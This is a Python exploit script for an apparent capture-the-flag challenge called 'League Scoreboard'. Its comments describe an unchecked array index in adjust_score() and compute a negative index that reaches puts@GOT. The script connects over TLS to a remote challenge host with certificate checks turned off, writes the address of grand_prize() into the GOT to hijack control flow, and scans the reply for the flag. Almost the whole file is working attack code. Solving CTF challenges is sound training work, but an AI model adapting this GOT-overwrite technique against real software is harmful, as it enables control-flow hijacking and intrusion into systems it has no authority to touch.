#!/usr/bin/env python3
# League Scoreboard pwn - OOB array write -> GOT overwrite -> grand_prize()
# adjust_score() does scores[index] = value with no bounds check.
# Non-PIE, Partial RELRO (GOT writable).
#   scores      = 0x4040c0
#   puts@GOT    = 0x404010   -> index (0x404010-0x4040c0)/8 = -22
#   grand_prize = 0x401394   = 4199316  (reads getenv-populated flag, printf, exit)
# After adjust_score returns, main calls puts() to redraw the menu -> grand_prize().
import socket, ssl, sys, time

HOST = "l-2b04235472184ae2-8080.c3a73070.tb7.in"
PORT = 443

INDEX = -22
VALUE = 0x401394   # &grand_prize

def main():
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    raw = socket.create_connection((HOST, PORT), timeout=10)
    s = ctx.wrap_socket(raw, server_hostname=HOST)
    s.settimeout(4)

    def send(line):
        s.sendall((line + "\n").encode())
        time.sleep(0.3)

    # 1) adjust score, then index / value
    send("1")
    send(str(INDEX))
    send(str(VALUE))

    # drain everything the service prints (includes JACKPOT line) until it closes
    time.sleep(0.5)
    buf = b""
    try:
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            buf += chunk
    except Exception:
        pass

    out = buf.decode(errors="replace")
    sys.stdout.write(out)
    for ln in out.splitlines():
        if "ctf7{" in ln or "JACKPOT" in ln:
            print("\n[+] " + ln.strip())

if __name__ == "__main__":
    main()
